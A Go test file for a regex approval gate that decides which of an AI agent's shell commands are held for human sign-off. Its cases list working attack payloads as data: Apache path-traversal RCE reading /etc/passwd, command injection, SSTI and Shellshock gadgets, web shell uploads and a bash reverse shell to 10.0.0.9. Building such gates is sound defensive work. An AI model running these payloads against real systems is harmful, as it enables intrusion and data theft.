package db

import (
	"encoding/json"
	"regexp"
	"strings"
	"testing"
	"time"
)

// TestImpactRules evaluates the approval rules like the interceptor does: regex over
// the JSON-encoded tool input. "exec" and "shell" name the rule that must hold the
// call; "" means an ordinary command that must run without anyone being asked.
func TestImpactRules(t *testing.T) {
	exec, shell := regexp.MustCompile(impactExecPattern), regexp.MustCompile(impactShellPattern)
	cases := []struct{ want, cmd string }{
		// ── the lab run: CVE-2021-41773 / 42013 ──
		{"exec", `curl -s --path-as-is -X POST "http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh" --data 'echo Content-Type: text/plain; echo; cat /etc/passwd'`},
		{"exec", `curl -s --path-as-is "$B/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh" -d "$BODY"`},
		{"exec", `curl --http1.1 --path-as-is 'http://webapp/cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh' -d @body`},
		{"exec", `curl --path-as-is http://webapp/cgi-bin/.%2e/.%2e/.%2e/usr/bin/id`},
		{"exec", "python3 - <<'EOF'\nimport socket\np = \"/cgi-bin/\" + \".%2e/\" * 4 + \"bin/sh\"\ns.send(('POST ' + p).encode())\nEOF"},
		{"exec", `curl --path-as-is http://webapp/cgi-bin/../../../bin/bash -d x`},
		{"exec", `curl 'http://t/scripts/..%c0%af../winnt/system32/cmd.exe?/c+dir'`},
		{"exec", `curl --path-as-is http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e/usr/sbin/reboot`},
		{"exec", `curl --path-as-is http://webapp/cgi-bin/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/bin/httpd`},
		// the program kept apart from the URL
		{"exec", `for p in etc/passwd bin/id; do curl -s --path-as-is "http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e/$p"; done`},
		{"exec", `PFX='http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e'; for p in '/etc' '/usr/bin/id' '/var'; do curl -s --path-as-is "$PFX$p"; done`},
		{"exec", "for p in \\\n  etc/passwd \\\n  usr/sbin/httpd\ndo curl --path-as-is \"$B/cgi-bin/.%%32%65/.%%32%65/.%%32%65/$p\"; done"},
		{"exec", `P=bin/id; curl --path-as-is "http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e/$P"`},
		{"exec", `L=(etc/passwd bin/date); for p in "${L[@]}"; do curl --path-as-is "http://webapp/cgi-bin/.%2e/.%2e/.%2e/$p"; done`},
		{"exec", "cat > l.txt <<EOF\netc/passwd\nbin/id\nEOF\nwhile read p; do curl --path-as-is \"http://webapp/cgi-bin/.%2e/.%2e/.%2e/$p\"; done < l.txt"},
		{"exec", "import socket\nfor p in ['/etc/passwd', '/bin/date']:\n    s.send(('GET /cgi-bin/' + '.%2e/' * 4 + p).encode())"},
		// ── command injection ──
		{"exec", `curl 'http://t/ping?ip=127.0.0.1;id'`},
		{"exec", `curl "http://t/ping?ip=127.0.0.1|whoami"`},
		{"exec", `curl "http://t/ping?ip=127.0.0.1%3Bid"`},
		{"exec", `curl "http://t/ping?ip=1%0Acat%20/etc/passwd"`},
		{"exec", `curl 'http://t/ping?ip=$(id)'`},
		{"exec", `curl "http://t/ping?ip=\$(whoami)"`},
		{"exec", `curl http://t/ping -d 'ip=127.0.0.1; sleep 5'`},
		{"exec", `curl http://t/ping --data "ip=127.0.0.1|id"`},
		{"exec", `curl -X POST http://t/api -H 'Content-Type: application/json' -d '{"host":"x$(id)"}'`},
		{"exec", "import requests\nfor p in ['127.0.0.1;id', '127.0.0.1|whoami']:\n    requests.get(u, params={'ip': p})"},
		{"exec", "import requests\nfor p in (\"$(id)\", \"`id`\"):\n    requests.get(u, params={'ip': p})"},
		// ── web shell / debug parameter ──
		{"exec", `curl 'http://t/uploads/x.php?cmd=id'`},
		{"exec", `curl http://t/debug -d 'cmd=whoami'`},
		{"exec", `curl http://t/actuator/run -d '{"cmd":"uname -a"}'`},
		// ── code-execution gadgets ──
		{"exec", `curl http://t/ -H "X: %{(#a=@java.lang.Runtime@getRuntime().exec('id'))}"`},
		{"exec", `curl 'http://t/?name={{config.__class__.__init__.__globals__["os"].popen("id").read()}}'`},
		{"exec", `curl http://t/cgi-bin/test -A '() { :;}; echo; /usr/bin/id'`},
		{"exec", `curl 'http://t/?s=/index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id'`},
		{"exec", `curl 'http://t/php-cgi.exe?%ADd+allow_url_include%3d1' -d '<?php echo 1;'`},
		// ── remote command tools ──
		{"exec", `ssh -o StrictHostKeyChecking=no app@10.0.0.5 'id'`},
		{"exec", `nuclei -u http://t -tags cve,rce -silent`},

		// ── shells, file writes, lateral tools: never covered by a CVE approval ──
		{"shell", `curl http://t/x -d 'c=bash -i >& /dev/tcp/10.0.0.9/4444 0>&1'`},
		{"shell", `msfconsole -q -x "use exploit/multi/http/x; run"`},
		{"shell", `impacket-wmiexec corp/u:p@10.0.0.5 whoami`},
		{"shell", `nxc smb 10.0.0.5 -u a -p b -x whoami`},
		{"shell", `sqlmap -u 'http://t/?id=1' --batch --os-shell`},
		{"shell", `curl -X PUT http://t/shell.jsp -d @s.jsp`},
		{"shell", `curl http://t/ -d 'class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp'`},
		{"shell", `curl "http://t/?id=1 UNION SELECT 1 INTO OUTFILE '/var/www/x.php'"`},

		// ── read-only probes, tier 0-2 ──
		{"", `curl -sI http://webapp/`},
		{"", `curl -s --path-as-is "http://webapp/icons/.%2e/.%2e/.%2e/.%2e/etc/hostname"`},
		{"", `curl -s --path-as-is http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd`},
		{"", "curl -s --path-as-is http://webapp/icons/.%2e/.%2e/etc/hostname -o out.txt\n/usr/bin/python3 parse.py out.txt; cat out.txt"},
		// the lab's existence checks: data files and directories, plus local tools
		{"", `PFX='http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e'; for p in '/root' '/etc' '/usr/local/apache2/cgi-bin' '/usr/bin/' '/proc/version'; do curl -s --path-as-is "$PFX$p"; done`},
		{"", "#!/bin/bash\nU=http://webapp/cgi-bin/.%2e/.%2e/.%2e/.%2e\nfor p in etc/passwd etc/hosts; do\n  /usr/bin/curl -s --path-as-is \"$U/$p\" -o out.txt\ndone\n/usr/bin/python3 parse.py out.txt"},
		{"", "#!/usr/bin/env python3\nimport socket\nfor p in ['/etc/passwd', '/etc/hosts']:\n    s.send(('GET /cgi-bin/' + '.%2e/' * 4 + p).encode())"},
		{"", `for p in bin/id etc/passwd; do ls -l "/$p"; done; curl -s http://webapp/cgi-bin/printenv`},
		{"", `curl -s http://webapp/cgi-bin/ -o /dev/null -w '%{http_code}\n'; curl -s http://webapp/cgi-bin/printenv | head -20`},
		{"", `for p in test-cgi printenv status; do curl -s -o /dev/null -w "$p %{http_code}\n" "http://webapp/cgi-bin/$p"; done`},
		{"", `curl -s "http://t/?q={{7*7}}" | grep 49`},
		{"", `curl -s 'http://t/item?id=1%27%20AND%20SLEEP(5)--%20-' -o r.txt; cat r.txt`},
		{"", `curl -s "http://t/item?id=1;SELECT pg_sleep(5)"`},
		{"", `sqlmap -u 'http://t/item?id=1' --batch --level 1`},
		{"", `nuclei -u http://t -t "$T/$tp" -etags intrusive,dos,fuzz,rce -rl 10 -jsonl -o n.jsonl`},
		{"", `nmap -sV -p 22,80,443 10.0.0.5`},
		{"", `ffuf -u http://t/FUZZ -w words.txt -mc 200,301 -rate 20`},
		{"", `curl -H 'X-Api: ${jndi:dns://x.oast.example.com/a}' http://t/`},
		// ── the agent's own shell ──
		{"", `curl -s http://t/api | jq . ; id`},
		{"", `curl -s "http://t/api?a=1&b=2" | cat -A | head`},
		{"", `curl -s "http://t/api?token=$(cat token.txt)"`},
		{"", "curl -s \"http://t/api?t=`cat token.txt`\""},
		{"", `curl -s http://t/api -H "Authorization: Bearer $(cat tok)" -d "{\"id\":\"$ID\"}"`},
		{"", `curl -s http://t/api -d '{"t":"'$(cat tok)'"}'; cat out.json`},
		{"", `curl -s http://t/ -H 'Cookie: sid=abc; id=5; env=prod' -H 'Accept: text/html;q=0.9'`},
		{"", `curl -s http://t/ -A 'Mozilla/5.0 (X11; Linux x86_64)' ; ls -la`},
		{"", "#!/bin/bash\nset -e\ncurl -s http://t/ > a.html\nwhoami && uname -a"},
		{"", `bash -c 'curl -s http://t/ | sha256sum'; printenv HTTPS_PROXY`},
		{"", "python3 - <<'EOF'\nimport requests, subprocess\nr = requests.get('http://t/')\nopen('a.txt','w').write(r.text)\nprint(r.status_code)\nEOF\ncat 'a.txt'"},
		{"", `python3 -c "import requests; print(requests.get('http://t/').status_code)"; cat "notes.txt"`},
		{"", `grep -rn 'getRuntime().exec\|xp_cmdshell' src/`},
		{"", `ssh -o BatchMode=yes -o PreferredAuthentications=none root@10.0.0.5`},
		{"", `ssh-keyscan 10.0.0.5`},
		{"", `nc -vz 10.0.0.5 6379`},
	}
	for _, c := range cases {
		b, _ := json.Marshal(map[string]string{"command": c.cmd})
		in := string(canonicalForTest(b))
		got := ""
		switch {
		case shell.MatchString(in):
			got = "shell"
		case exec.MatchString(in):
			got = "exec"
		}
		if got != c.want {
			m := exec.FindString(in)
			t.Errorf("held by %q, want %q: %s\n   match: %s", got, c.want, c.cmd, m)
		}
	}
}

// canonicalForTest undoes json.Marshal's HTML escaping, as the interceptor's
// canonical form does.
func canonicalForTest(b []byte) []byte {
	return []byte(strings.NewReplacer(`\u003c`, "<", `\u003e`, ">", `\u0026`, "&").Replace(string(b)))
}

// A large script must not make the gate slow: it runs on every tool call.
func TestImpactRulesSpeed(t *testing.T) {
	in := `{"command":"` + strings.Repeat(`curl -s http://t/a?b=c -H 'X: y' -d 'q=1' | grep id; requests.get(u) `, 1500) + `"}`
	start := time.Now()
	regexp.MustCompile(impactExecPattern).MatchString(in)
	regexp.MustCompile(impactShellPattern).MatchString(in)
	if d := time.Since(start); d > 3*time.Second {
		t.Fatalf("%d KB of input took %v", len(in)/1024, d)
	} else {
		t.Logf("%d KB in %v", len(in)/1024, d)
	}
}
